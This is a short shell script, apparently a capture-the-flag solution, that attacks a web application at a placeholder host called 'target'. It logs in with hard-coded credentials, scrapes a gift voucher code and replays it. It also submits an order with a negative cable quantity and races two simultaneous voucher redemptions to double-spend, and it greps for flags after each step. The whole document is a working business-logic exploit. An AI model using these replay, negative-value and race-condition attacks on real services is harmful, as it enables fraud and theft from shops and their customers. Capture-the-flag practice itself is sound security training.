cd "$(mktemp -d)"
curl -s -c jar -d "user=mia&password=mia123" http://target/login
code=$(curl -s -b jar http://target/account | grep -o 'GIFT-[A-Z0-9]*' | tail -1)
curl -s -b jar -d "code=$code" http://target/voucher > /dev/null
echo "again=$(curl -s -i -b jar -d "code=$code" http://target/voucher | head -1 | cut -d' ' -f2 | tr -d '\r')"
echo "negative=$(curl -s -b jar -d "station=1&cable=-187" http://target/order | grep -o 'FLAG{[0-9a-f]*}')"
code=$(curl -s -b jar http://target/account | grep -o 'GIFT-[A-Z0-9]*' | head -1)
curl -s -b jar -d "code=$code" http://target/voucher > one & curl -s -b jar -d "code=$code" http://target/voucher > two & wait
echo "twice=$(curl -s -b jar http://target/account | grep -o 'FLAG{[0-9a-f]*}')"
